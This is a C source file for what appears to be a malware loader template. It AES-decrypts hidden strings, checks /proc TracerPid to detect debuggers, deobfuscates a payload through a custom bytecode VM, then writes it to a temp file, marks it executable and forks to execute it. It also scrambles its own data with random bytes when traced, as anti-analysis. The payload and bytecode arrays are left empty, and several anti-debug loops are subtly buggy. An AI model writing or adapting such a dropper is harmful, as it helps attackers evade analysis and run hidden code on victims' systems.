#define _XOPEN_SOURCE 700

#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <unistd.h>
#include <time.h>

typedef struct
{
    uint8_t *data;
    size_t len;
} SecretBuffer;

typedef struct
{
    const uint8_t *cipher;
    size_t cipher_len;
    size_t plain_len;
} EncryptedBlob;

static void release_secret(SecretBuffer *secret);
static int aes_decrypt_blob(const EncryptedBlob *blob, SecretBuffer *secret);
static int recover_proc_status_path(SecretBuffer *secret);
static int recover_tracer_pid_label(SecretBuffer *secret);

static int is_being_traced(void)
{
    SecretBuffer path_secret = {0};
    SecretBuffer tracer_pid_label = {0};
    FILE *status_file;
    char line[256];
    int traced = 0;

    if (!recover_proc_status_path(&path_secret) || !recover_tracer_pid_label(&tracer_pid_label))
    {
        release_secret(&path_secret);
        release_secret(&tracer_pid_label);
        return 0;
    }

    status_file = fopen((const char *)path_secret.data, "r");
    if (status_file == NULL)
    {
        release_secret(&path_secret);
        release_secret(&tracer_pid_label);
        return 0;
    }

    release_secret(&path_secret);

    while (fgets(line, sizeof(line), status_file) != NULL)
    {
        if (strncmp(line, (const char *)tracer_pid_label.data, tracer_pid_label.len) == 0)
        {
            traced = atoi(line + tracer_pid_label.len) != 0;
            break;
        }
    }

    fclose(status_file);
    release_secret(&tracer_pid_label);
    return traced;
}

static const uint8_t kAesKey[32] = {
    0x1D,
    0x29,
    0x37,
    0x58,
    0x6F,
    0x0E,
    0x83,
    0xD4,
    0xBF,
    0xC1,
    0x12,
    0x76,
    0xE3,
    0x84,
    0x4E,
    0x22,
    0x10,
    0x35,
    0x0D,
    0x78,
    0xA2,
    0x9A,
    0xDD,
    0x90,
    0x61,
    0xFA,
    0xE8,
    0xA1,
    0xC2,
    0x4A,
    0x54,
    0xF0,
};

static const uint8_t kAesIv[16] = {
    0x5C,
    0xA3,
    0xF9,
    0x6E,
    0x69,
    0xF4,
    0x07,
    0xB5,
    0xAE,
    0xB8,
    0x72,
    0x9F,
    0x1E,
    0xE3,
    0x21,
    0xDF,
};
/*
 * Primitive-op bytecode specialized for the current payload length.
 * If kHexData changes length, regenerate this table.
 */
static uint8_t kProgram[] = {

};

static const size_t kTempPathPlainLen = 11;
static const size_t kProcStatusPathPlainLen = 17;
static const size_t kTracerPidLabelPlainLen = 10;

static const size_t kHexDataPlainLen = 0; // Define the missing constant

static const uint8_t kHexDataCipher[] = {
    // Add your encrypted hex data here
};

static const uint8_t kTempPathCipher[] = {
    0x34,
    0x14,
    0xA8,
    0x68,
    0x2F,
    0x3B,
    0x3F,
    0xE6,
    0xEB,
    0xFF,
    0x38,
    0x58,
    0x0D,
    0x0E,
    0x03,
    0x15,
};

static const uint8_t kProcStatusPathCipher[] = {
    0x9B,
    0x9E,
    0x84,
    0xAA,
    0x59,
    0xFF,
    0x61,
    0x54,
    0xE1,
    0x4C,
    0xC0,
    0x50,
    0x1C,
    0xB4,
    0xC9,
    0xA7,
    0x14,
    0xA2,
    0x73,
    0xA7,
    0x62,
    0x4B,
    0x60,
    0xFA,
    0xA0,
    0xC9,
    0x0F,
    0xB5,
    0x9D,
    0xB5,
    0xFA,
    0x13,
};

static const uint8_t kTracerPidLabelCipher[] = {
    0x8B,
    0xF0,
    0xE0,
    0x28,
    0x35,
    0x8D,
    0x18,
    0xA7,
    0xB0,
    0xC6,
    0x7F,
    0x16,
    0x0A,
    0x26,
    0x87,
    0x73,
};

static const uint8_t kMask[] = {
    0x89,
    0xB0,
    0xA1,
    0xF0,
    0x46,
    0x7B,
    0x31,
    0xF0,
    0xF4,
    0xF5,
    0x2E,
    0x11,
    0x89,
    0xB0,
    0x86,
    0x9D,
    0x7E,
    0x05,
    0x56,
    0x62,
    0x28,
    0xBF,
    0x9B,
    0xE1,
    0x24,
    0x3E,
    0xE0,
    0x25,
    0x10,
    0xBB,
    0xB8,
    0xEC,
    0xF4,
    0xC5,
    0x3E,
    0x72,
    0x75,
    0xC4,
    0x92,
    0x36,
    0xB3,
    0xC3,
    0x28,
    0xCA,
    0xF4,
    0xE1,
    0xE8,
    0xBA,
    0xBD,
    0x9D,
    0xBC,
    0xF5,
    0xD8,
    0x6D,
    0x93,
    0x4D,
    0x28,
    0xD7,
    0xAC,
    0x7E,
    0x43,
    0xA5,
    0x82,
    0xD8,
    0xAC,
    0x7F,
    0x0D,
    0x9D,
    0x35,
    0xD1,
    0x0D,
    0x54,
    0x8C,
    0xA0,
    0x61,
    0xCA,
    0x20,
    0x94,
    0xFE,
    0x77,
    0x51,
    0xE4,
    0xAE,
    0x64,
    0x3D,
    0x85,
    0xE6,
    0x67,
    0x04,
    0x65,
    0x14,
    0xA0,
    0x9C,
    0xAC,
    0x82,
    0x1D,
    0x1F,
    0x0D,
    0x5B,
    0x8D,
    0xD2,
    0x3A,
    0x15,
    0x1B,
    0xD5,
    0x2B,
    0x98,
    0x10,
    0x72,
    0xDF,
    0x5D,
    0x34,
    0x5C,
    0x2B,
    0xCA,
    0x6D,
    0x7F,
    0x0B,
    0x09,
    0x46,
    0x23,
    0x45,
    0x89,
    0x40,
    0xFF,
    0x48,
    0x4F,
    0x48,
    0xBA,
    0x87,
    0x29,
    0xFF,
    0xF5,
    0x7E,
    0x2D,
    0xBC,
    0x99,
    0x2E,
    0x54,
    0x66,
    0x86,
    0xC9,
    0xA4,
    0x6E,
    0xC6,
    0xF2,
    0x3E,
    0x24,
    0x24,
    0xD3,
    0xFF,
    0x07,
    0x3E,
    0x9E,
    0x5C,
    0x82,
    0x00,
    0x99,
    0x0D,
    0x30,
    0x98,
    0x9E,
    0x91,
    0xDE,
    0xA8,
    0x0D,
    0x04,
    0xD2,
    0xEF,
    0xE8,
    0xE4,
    0x60,
    0xE6,
    0x74,
    0x37,
    0x00,
    0xD4,
    0xFD,
    0xCC,
    0x96,
    0xDC,
    0xBE,
    0x0D,
    0x57,
    0x9A,
    0x4D,
    0xC0,
    0xF6,
    0x48,
    0x77,
    0xB6,
    0xD8,
    0x40,
    0x8E,
    0xD5,
    0xFD,
    0x13,
    0x2C,
    0x24,
    0x33,
    0xC7,
    0x0A,
    0x9A,
    0xD0,
    0xBB,
    0xB0,
    0x20,
    0x6C,
    0x91,
    0xDB,
    0xC9,
    0xCC,
    0x5E,
    0x91,
    0x13,
    0xC9,
    0x28,
    0xAF,
    0x74,
    0xAA,
    0x7C,
    0x0B,
    0xED,
    0xE2,
    0x91,
    0x18,
    0xCD,
    0x8F,
    0x5B,
    0xFB,
    0x10,
    0xD8,
    0xFB,
    0xF9,
    0x3A,
    0xD2,
    0xF7,
    0x07,
    0xCD,
    0x8F,
    0x77,
    0x99,
    0xF4,
    0xD7,
    0xE9,
    0x53,
    0xA2,
    0x17,
    0x7D,
    0x37,
    0x79,
    0x61,
    0x42,
    0xE3,
    0x15,
    0x02,
};

enum
{
    OP_AND = 1,
    OP_OR = 2,
    OP_NOT = 3,
    OP_JMP = 4,
    OP_HALT = 5,
    OP_XOR_MASK_RANGE = 6,
    OP_REVERSE_XOR_BLOCKS = 7,
};

typedef struct
{
    uint8_t *mem;
    const uint8_t *program;
    size_t mem_size;
    size_t program_len;
    size_t ip;
} Vm;

typedef struct
{
    uint8_t round_keys[240];
    uint8_t sbox[256];
    uint8_t inv_sbox[256];
} Aes256Ctx;

static SecretBuffer empty_secret(void)
{
    SecretBuffer secret;
    secret.data = NULL;
    if (is_being_traced())
    {
        for (int i = 0; i < sizeof(kProgram); ++i)
        {
            kProgram[i] ^= rand() % 256;
        }
    }
    secret.len = 0;
    return secret;
}

static void burn_bytes(void *ptr, size_t len)
{
    volatile uint8_t *cursor = (volatile uint8_t *)ptr;
    size_t i;

    for (i = 0; i < len; ++i)
    {
        cursor[i] = 0;
    }
}

static void release_secret(SecretBuffer *secret)
{
    if (secret->data != NULL)
    {
        burn_bytes(secret->data, secret->len);
        free(secret->data);
        secret->data = NULL;
    }
    secret->len = 0;
}

static EncryptedBlob get_hex_blob(void)
{
    EncryptedBlob blob;
    blob.cipher = kHexDataCipher;
    blob.cipher_len = sizeof(kHexDataCipher);
    blob.plain_len = kHexDataPlainLen;
    return blob;
}

static EncryptedBlob get_temp_path_blob(void)
{
    EncryptedBlob blob;
    blob.cipher = kTempPathCipher;
    blob.cipher_len = sizeof(kTempPathCipher);
    blob.plain_len = kTempPathPlainLen;
    return blob;
}

static EncryptedBlob get_proc_status_path_blob(void)
{
    EncryptedBlob blob;
    blob.cipher = kProcStatusPathCipher;
    blob.cipher_len = sizeof(kProcStatusPathCipher);
    blob.plain_len = kProcStatusPathPlainLen;
    return blob;
}

static EncryptedBlob get_tracer_pid_label_blob(void)
{
    EncryptedBlob blob;
    blob.cipher = kTracerPidLabelCipher;
    blob.cipher_len = sizeof(kTracerPidLabelCipher);
    blob.plain_len = kTracerPidLabelPlainLen;
    return blob;
}

static uint8_t aes_xtime(uint8_t value)
{
    return (uint8_t)(((value << 1) & 0xFFU) ^ ((value & 0x80U) ? 0x1BU : 0U));
}

static uint8_t aes_gf_mul(uint8_t lhs, uint8_t rhs)
{
    uint8_t result = 0;
    uint8_t value = lhs;
    uint8_t factor = rhs;
    int i;

    for (i = 0; i < 8; ++i)
    {
        if ((factor & 1U) != 0U)
        {
            result ^= value;
        }
        factor >>= 1;
        value = (uint8_t)(((value << 1) & 0xFEU) ^ ((value & 0x80U) ? 0x1BU : 0U));
    }
    return result;
}

static uint8_t aes_gf_pow(uint8_t value, uint8_t power)
{
    uint8_t result = 1;
    uint8_t base = value;
    uint8_t exponent = power;

    while (exponent != 0U)
    {
        if ((exponent & 1U) != 0U)
        {
            result = aes_gf_mul(result, base);
        }
        exponent >>= 1;
        base = aes_gf_mul(base, base);
    }
    return result;
}

static uint8_t aes_rotl8(uint8_t value, unsigned shift)
{
    return (uint8_t)((value << shift) | (value >> (8U - shift)));
}

static uint8_t aes_inverse(uint8_t value)
{
    if (value == 0U)
    {
        return 0U;
    }
    return aes_gf_pow(value, 254U);
}

static uint8_t aes_sbox_byte(uint8_t value)
{
    uint8_t inv = aes_inverse(value);
    return (uint8_t)(inv ^ aes_rotl8(inv, 1) ^ aes_rotl8(inv, 2) ^
                     aes_rotl8(inv, 3) ^ aes_rotl8(inv, 4) ^ 0x63U);
}

static void aes_init_sboxes(Aes256Ctx *ctx)
{
    size_t i;

    for (i = 0; i < 256U; ++i)
    {
        uint8_t sbox = aes_sbox_byte((uint8_t)i);
        ctx->sbox[i] = sbox;
        ctx->inv_sbox[sbox] = (uint8_t)i;
    }
}

static void aes_copy_word(uint8_t dst[4], const uint8_t *src)
{
    memcpy(dst, src, 4U);
}

static void aes_rot_word(uint8_t word[4])
{
    uint8_t first = word[0];
    word[0] = word[1];
    word[1] = word[2];
    word[2] = word[3];
    word[3] = first;
}

static void aes_sub_word(const Aes256Ctx *ctx, uint8_t word[4])
{
    size_t i;

    for (i = 0; i < 4U; ++i)
    {
        word[i] = ctx->sbox[word[i]];
    }
}

static uint8_t aes_next_rcon(uint8_t value)
{
    return aes_gf_mul(value, 2U);
}

static void aes_expand_key(Aes256Ctx *ctx)
{
    size_t generated = sizeof(kAesKey);
    uint8_t temp[4];
    uint8_t rcon = 1U;

    memcpy(ctx->round_keys, kAesKey, sizeof(kAesKey));

    while (generated < sizeof(ctx->round_keys))
    {
        aes_copy_word(temp, ctx->round_keys + generated - 4U);
        if ((generated % sizeof(kAesKey)) == 0U)
        {
            aes_rot_word(temp);
            aes_sub_word(ctx, temp);
            temp[0] ^= rcon;
            rcon = aes_next_rcon(rcon);
        }
        else if ((generated % sizeof(kAesKey)) == 16U)
        {
            aes_sub_word(ctx, temp);
        }

        ctx->round_keys[generated] =
            (uint8_t)(ctx->round_keys[generated - sizeof(kAesKey)] ^ temp[0]);
        generated += 1U;
        ctx->round_keys[generated] =
            (uint8_t)(ctx->round_keys[generated - sizeof(kAesKey)] ^ temp[1]);
        generated += 1U;
        ctx->round_keys[generated] =
            (uint8_t)(ctx->round_keys[generated - sizeof(kAesKey)] ^ temp[2]);
        generated += 1U;
        ctx->round_keys[generated] =
            (uint8_t)(ctx->round_keys[generated - sizeof(kAesKey)] ^ temp[3]);
        generated += 1U;
    }
}

static void aes_init_ctx(Aes256Ctx *ctx)
{
    aes_init_sboxes(ctx);
    aes_expand_key(ctx);
}

static const uint8_t *aes_round_key(const Aes256Ctx *ctx, size_t round_index)
{
    return ctx->round_keys + (round_index * 16U);
}

static void aes_add_round_key(uint8_t state[16], const uint8_t *round_key)
{
    size_t i;

    for (i = 0; i < 16U; ++i)
    {
        state[i] ^= round_key[i];
    }
}

static void aes_inv_sub_bytes(const Aes256Ctx *ctx, uint8_t state[16])
{
    size_t i;

    for (i = 0; i < 16U; ++i)
    {
        state[i] = ctx->inv_sbox[state[i]];
    }
}

static void aes_inv_shift_rows(uint8_t state[16])
{
    uint8_t tmp;

    tmp = state[13];
    state[13] = state[9];
    state[9] = state[5];
    state[5] = state[1];
    state[1] = tmp;

    tmp = state[2];
    state[2] = state[10];
    state[10] = tmp;
    tmp = state[6];
    state[6] = state[14];
    state[14] = tmp;

    tmp = state[3];
    state[3] = state[7];
    state[7] = state[11];
    state[11] = state[15];
    state[15] = tmp;
}

static void aes_inv_mix_column(uint8_t column[4])
{
    uint8_t a0 = column[0];
    uint8_t a1 = column[1];
    uint8_t a2 = column[2];
    uint8_t a3 = column[3];

    column[0] = (uint8_t)(aes_gf_mul(a0, 14U) ^ aes_gf_mul(a1, 11U) ^
                          aes_gf_mul(a2, 13U) ^ aes_gf_mul(a3, 9U));
    column[1] = (uint8_t)(aes_gf_mul(a0, 9U) ^ aes_gf_mul(a1, 14U) ^
                          aes_gf_mul(a2, 11U) ^ aes_gf_mul(a3, 13U));
    column[2] = (uint8_t)(aes_gf_mul(a0, 13U) ^ aes_gf_mul(a1, 9U) ^
                          aes_gf_mul(a2, 14U) ^ aes_gf_mul(a3, 11U));
    column[3] = (uint8_t)(aes_gf_mul(a0, 11U) ^ aes_gf_mul(a1, 13U) ^
                          aes_gf_mul(a2, 9U) ^ aes_gf_mul(a3, 14U));
}

static void aes_inv_mix_columns(uint8_t state[16])
{
    size_t i;

    for (i = 0; i < 16U; i += 4U)
    {
        aes_inv_mix_column(state + i);
    }
}

static void aes_xor_block(uint8_t dst[16], const uint8_t lhs[16], const uint8_t rhs[16])
{
    size_t i;

    for (i = 0; i < 16U; ++i)
    {
        dst[i] = (uint8_t)(lhs[i] ^ rhs[i]);
    }
}

static void aes_decrypt_block(const Aes256Ctx *ctx, uint8_t output[16], const uint8_t input[16])
{
    uint8_t state[16];
    int round;

    memcpy(state, input, 16U);
    aes_add_round_key(state, aes_round_key(ctx, 14U));

    for (round = 13; round > 0; --round)
    {
        aes_inv_shift_rows(state);
        aes_inv_sub_bytes(ctx, state);
        aes_add_round_key(state, aes_round_key(ctx, (size_t)round));
        aes_inv_mix_columns(state);
    }

    aes_inv_shift_rows(state);
    aes_inv_sub_bytes(ctx, state);
    aes_add_round_key(state, aes_round_key(ctx, 0U));
    memcpy(output, state, 16U);
    burn_bytes(state, sizeof(state));
}

static int aes_valid_padding(const uint8_t *buf, size_t len, size_t *plain_len)
{
    size_t pad;
    size_t i;

    if (len == 0U)
    {
        return 0;
    }

    pad = buf[len - 1U];
    if (pad == 0U || pad > 16U || pad > len)
    {
        return 0;
    }

    for (i = 0; i < pad; ++i)
    {
        if (buf[len - 1U - i] != pad)
        {
            return 0;
        }
    }

    *plain_len = len - pad;
    return 1;
}

static int aes_decrypt_blob(const EncryptedBlob *blob, SecretBuffer *secret)
{
    Aes256Ctx ctx;
    uint8_t prev[16];
    uint8_t block[16];
    uint8_t mixed[16];
    uint8_t *out;
    size_t offset;
    size_t plain_len = 0;

    if ((blob->cipher_len == 0U) || ((blob->cipher_len % 16U) != 0U))
    {
        return 0;
    }

    out = malloc(blob->cipher_len + 1U);
    if (out == NULL)
    {
        return 0;
    }

    aes_init_ctx(&ctx);
    memcpy(prev, kAesIv, sizeof(prev));

    for (offset = 0; offset < blob->cipher_len; offset += 16U)
    {
        aes_decrypt_block(&ctx, block, blob->cipher + offset);
        aes_xor_block(mixed, block, prev);
        memcpy(out + offset, mixed, 16U);
        memcpy(prev, blob->cipher + offset, 16U);
    }

    if (!aes_valid_padding(out, blob->cipher_len, &plain_len) || plain_len != blob->plain_len)
    {
        burn_bytes(out, blob->cipher_len + 1U);
        free(out);
        burn_bytes(&ctx, sizeof(ctx));
        return 0;
    }

    out[plain_len] = 0;
    secret->data = out;
    secret->len = plain_len;
    burn_bytes(prev, sizeof(prev));
    burn_bytes(block, sizeof(block));
    burn_bytes(mixed, sizeof(mixed));
    burn_bytes(&ctx, sizeof(ctx));
    return 1;
}

static int recover_hex_data(SecretBuffer *secret)
{
    EncryptedBlob blob = get_hex_blob();
    return aes_decrypt_blob(&blob, secret);
}

static int recover_temp_path(SecretBuffer *secret)
{
    EncryptedBlob blob = get_temp_path_blob();
    return aes_decrypt_blob(&blob, secret);
}

static int recover_proc_status_path(SecretBuffer *secret)
{
    EncryptedBlob blob = get_proc_status_path_blob();
    return aes_decrypt_blob(&blob, secret);
}

static int recover_tracer_pid_label(SecretBuffer *secret)
{
    EncryptedBlob blob = get_tracer_pid_label_blob();
    return aes_decrypt_blob(&blob, secret);
}

static int hex_nibble(char c)
{
    if (c >= '0' && c <= '9')
    {
        return c - '0';
    }
    if (c >= 'a' && c <= 'f')
    {
        return 10 + (c - 'a');
    }
    if (c >= 'A' && c <= 'F')
    {
        return 10 + (c - 'A');
    }
    return -1;
}

static uint8_t *decode_hex(const char *hex, size_t *out_len)
{
    size_t hex_len = strlen(hex);
    uint8_t *buf;
    size_t i;

    if ((hex_len & 1U) != 0U)
    {
        return NULL;
    }

    *out_len = hex_len / 2;
    buf = malloc(*out_len);
    if (buf == NULL)
    {
        return NULL;
    }

    for (i = 0; i < *out_len; ++i)
    {
        int hi = hex_nibble(hex[i * 2]);
        int lo = hex_nibble(hex[i * 2 + 1]);

        if (hi < 0 || lo < 0)
        {
            free(buf);
            return NULL;
        }

        buf[i] = (uint8_t)((hi << 4) | lo);
    }

    return buf;
}

static uint32_t fetch_u32(const uint8_t *program, size_t *ip)
{
    uint32_t value = (uint32_t)program[*ip] |
                     ((uint32_t)program[*ip + 1] << 8) |
                     ((uint32_t)program[*ip + 2] << 16) |
                     ((uint32_t)program[*ip + 3] << 24);
    *ip += 4;
    return value;
}

static void vm_xor_mask_range(Vm *vm, uint32_t data_base, uint32_t mask_base,
                              uint32_t data_len, uint32_t mask_len)
{
    uint32_t i;

    for (i = 0; i < data_len; ++i)
    {
        vm->mem[data_base + i] ^= vm->mem[mask_base + (i % mask_len)];
    }
}

static void vm_reverse_chunk(Vm *vm, uint32_t data_base, uint32_t block_base,
                             uint32_t offset, uint32_t chunk_len, uint8_t key)
{
    uint32_t i;

    for (i = 0; i < chunk_len; ++i)
    {
        vm->mem[block_base + i] = (uint8_t)(vm->mem[data_base + offset + (chunk_len - 1U - i)] ^ key);
    }

    for (i = 0; i < chunk_len; ++i)
    {
        vm->mem[data_base + offset + i] = vm->mem[block_base + i];
    }
}

static void vm_reverse_xor_blocks(Vm *vm, uint32_t data_base, uint32_t block_base,
                                  uint32_t data_len, uint32_t block_size, uint32_t key_addr)
{
    uint32_t offset;
    uint8_t key = vm->mem[key_addr];

    for (offset = 0; offset < data_len; offset += block_size)
    {
        uint32_t remaining = data_len - offset;
        uint32_t chunk_len = remaining < block_size ? remaining : block_size;
        vm_reverse_chunk(vm, data_base, block_base, offset, chunk_len, key);
    }
}

static void run_vm(Vm *vm)
{
    if (!is_being_traced())
    {
        for (int i = 0; i < sizeof(kProgram); ++i)
        {
            kProgram[i] ^= 0x06;
        }
    }
    while (vm->ip < vm->program_len)
    {
        uint8_t opcode = vm->program[vm->ip++];

        switch (opcode)
        {
        case OP_AND:
        {
            uint32_t dst = fetch_u32(vm->program, &vm->ip);
            uint32_t lhs = fetch_u32(vm->program, &vm->ip);
            uint32_t rhs = fetch_u32(vm->program, &vm->ip);
            vm->mem[dst] = (uint8_t)(vm->mem[lhs] & vm->mem[rhs]);
            break;
        }
        case OP_OR:
        {
            uint32_t dst = fetch_u32(vm->program, &vm->ip);
            uint32_t lhs = fetch_u32(vm->program, &vm->ip);
            uint32_t rhs = fetch_u32(vm->program, &vm->ip);
            vm->mem[dst] = (uint8_t)(vm->mem[lhs] | vm->mem[rhs]);
            break;
        }
        case OP_NOT:
        {
            uint32_t dst = fetch_u32(vm->program, &vm->ip);
            uint32_t src = fetch_u32(vm->program, &vm->ip);
            vm->mem[dst] = (uint8_t)(~vm->mem[src]);
            break;
        }
        case OP_JMP:
        {
            uint32_t target = fetch_u32(vm->program, &vm->ip);
            vm->ip = target;
            break;
        }
        case OP_HALT:
            return;
        case OP_XOR_MASK_RANGE:
        {
            uint32_t data_base = fetch_u32(vm->program, &vm->ip);
            uint32_t mask_base = fetch_u32(vm->program, &vm->ip);
            uint32_t data_len = fetch_u32(vm->program, &vm->ip);
            uint32_t mask_len = fetch_u32(vm->program, &vm->ip);
            vm_xor_mask_range(vm, data_base, mask_base, data_len, mask_len);
            break;
        }
        case OP_REVERSE_XOR_BLOCKS:
        {
            uint32_t data_base = fetch_u32(vm->program, &vm->ip);
            uint32_t block_base = fetch_u32(vm->program, &vm->ip);
            uint32_t data_len = fetch_u32(vm->program, &vm->ip);
            uint32_t block_size = fetch_u32(vm->program, &vm->ip);
            uint32_t key_addr = fetch_u32(vm->program, &vm->ip);
            vm_reverse_xor_blocks(vm, data_base, block_base, data_len, block_size, key_addr);
            break;
        }
        default:
            exit(1);
        }
    }
}

static int create_temp_payload(SecretBuffer *path_secret)
{
    if (!recover_temp_path(path_secret))
    {
        return -1;
    }
    return mkstemp((char *)path_secret->data);
}

static int write_payload_bytes(int fd, const uint8_t *data, size_t data_len, const char *path)
{
    size_t total = 0;

    while (total < data_len)
    {
        ssize_t written = write(fd, data + total, data_len - total);

        if (written < 0)
        {
            close(fd);
            unlink(path);
            return 0;
        }

        total += (size_t)written;
    }

    return 1;
}

static int close_payload_file(int fd, const char *path)
{
    if (close(fd) != 0)
    {
        unlink(path);
        return 0;
    }
    return 1;
}

static int chmod_payload_file(char *path)
{
    if (is_being_traced())
    {
        for (int i = 0; i < sizeof(path); ++i)
        {
            path[i] ^= rand() % 256;
        }
    }
    if (chmod(path, 0700) != 0)
    {
        unlink(path);
        return 0;
    }
    return 1;
}

static int launch_payload(char *path)
{
    if (is_being_traced())
    {
        for (int i = 0; i < sizeof(path); ++i)
        {
            path[i] ^= rand() % 256;
        }
    }
    pid_t pid = fork();

    if (pid < 0)
    {
        unlink(path);
        return 0;
    }

    if (pid == 0)
    {
        if (is_being_traced())
        {
            for (int i = 0; i < sizeof(path); ++i)
            {
                path[i] ^= rand() % 256;
            }
        }
        execl(path, path, (char *)NULL);
        _exit(1);
    }

    return 1;
}

static int write_and_exec_payload(uint8_t *data, size_t data_len)
{
    SecretBuffer path_secret = empty_secret();
    int fd = create_temp_payload(&path_secret);
    int ok = 0;

    if (fd < 0)
    {
        return 0;
    }
    if (is_being_traced())
    {
        for (int i = 0; i < sizeof(data); ++i)
        {
            data[i] ^= rand() % 256;
        }
    }
    ok = write_payload_bytes(fd, data, data_len, (const char *)path_secret.data) &&
         close_payload_file(fd, (const char *)path_secret.data) &&
         chmod_payload_file((const char *)path_secret.data) &&
         launch_payload((const char *)path_secret.data);

    release_secret(&path_secret);
    return ok;
}

static size_t runner_data_len(void)
{
    return kHexDataPlainLen / 2U;
}

static size_t runner_mask_base(void)
{
    return runner_data_len();
}

static size_t runner_block_base(void)
{
    return runner_mask_base() + sizeof(kMask);
}

static size_t runner_zero_addr(void)
{
    return runner_block_base() + 256U;
}

static size_t runner_tmp1_addr(void)
{

    if (is_being_traced())
    {
        for (int i = 0; i < sizeof(kProgram); ++i)
        {
            kProgram[i] ^= rand() % 256;
        }
    }
    return runner_zero_addr() + 1U;
}

static size_t runner_tmp2_addr(void)
{
    return runner_tmp1_addr() + 1U;
}

static size_t runner_key0_addr(void)
{
    if (is_being_traced())
    {
        for (int i = 0; i < sizeof(kProgram); ++i)
        {
            kProgram[i] ^= rand() % 256;
        }
    }
    return runner_tmp2_addr() + 1U;
}

static size_t runner_mem_size(void)
{
    if (!is_being_traced())
    {
        for (int i = 0; i < sizeof(kProgram); ++i)
        {
            kProgram[i] ^= 0x31;
        }
    }
    return runner_key0_addr() + 5U;
}
static size_t runner_mem_size_(void)
{
    if (!is_being_traced())
    {
        for (int i = 0; i < sizeof(kProgram); ++i)
        {
            kProgram[i] ^= 0x10;
        }
    }
    return runner_key0_addr() + 5U;
}

static void seed_vm_keys(uint8_t *mem, size_t key0_addr)
{
    static const uint8_t kKeys[5] = {0xC3, 0x1F, 0xE8, 0x35, 0x8A};
    size_t i;

    for (i = 0; i < sizeof(kKeys); ++i)
    {
        mem[key0_addr + i] = kKeys[i];
    }
    if (!is_being_traced())
    {
        for (int i = 0; i < sizeof(kProgram); ++i)
        {
            kProgram[i] ^= 0x63;
        }
    }
}

static int prepare_vm_memory(uint8_t **mem_out, const uint8_t *decoded, size_t data_len)
{
    uint8_t *mem = calloc(runner_mem_size_(), 1);

    if (mem == NULL)
    {
        return 0;
    }
    if (!is_being_traced())
    {
        for (int i = 0; i < sizeof(kProgram); ++i)
        {
            kProgram[i] ^= 0xf3;
        }
    }
    memcpy(mem, decoded, data_len);
    memcpy(mem + runner_mask_base(), kMask, sizeof(kMask));
    seed_vm_keys(mem, runner_key0_addr());
    *mem_out = mem;
    return 1;
}

static void configure_vm(Vm *vm, uint8_t *mem)
{
    if (!is_being_traced())
    {
        for (int i = 0; i < sizeof(kProgram); ++i)
        {
            kProgram[i] ^= 0xf4;
        }
    }
    vm->mem = mem;
    vm->program = kProgram;
    vm->mem_size = runner_mem_size();
    vm->program_len = sizeof(kProgram);
    vm->ip = 0;
}

static int recover_plain_hex(SecretBuffer *hex_secret, uint8_t **decoded_out, size_t *data_len_out)
{
    uint8_t *decoded;
    size_t data_len = 0;
    if (is_being_traced())
    {
        for (int i = 0; i < sizeof(kProgram); ++i)
        {
            kProgram[i] ^= rand() % 256;
        }
    }
    if (!recover_hex_data(hex_secret))
    {
        return 0;
    }

    decoded = decode_hex((const char *)hex_secret->data, &data_len);
    if (decoded == NULL || data_len != runner_data_len())
    {
        free(decoded);
        return 0;
    }

    *decoded_out = decoded;
    *data_len_out = data_len;
    return 1;
}

int main(void)
{
    srand((unsigned int)time(NULL));
    if (is_being_traced())
    {
        for (int i = 0; i < sizeof(kProgram); ++i)
        {
            kProgram[i] ^= rand() % 256;
        }
    }

    SecretBuffer hex_secret = empty_secret();
    uint8_t *decoded = NULL;
    uint8_t *mem = NULL;
    Vm vm;
    size_t data_len = 0;
    int ok = 0;

    if (!is_being_traced())
    {
        for (int i = 0; i < sizeof(kProgram); ++i)
        {
            kProgram[i] ^= 0x43;
        }
    }

    if (!recover_plain_hex(&hex_secret, &decoded, &data_len))
    {
        release_secret(&hex_secret);
        return 1;
    }

    if (!prepare_vm_memory(&mem, decoded, data_len))
    {
        release_secret(&hex_secret);
        free(decoded);
        return 1;
    }

    configure_vm(&vm, mem);
    run_vm(&vm);
    ok = write_and_exec_payload(vm.mem, data_len);

    free(mem);
    free(decoded);
    release_secret(&hex_secret);
    return ok ? 0 : 1;
}
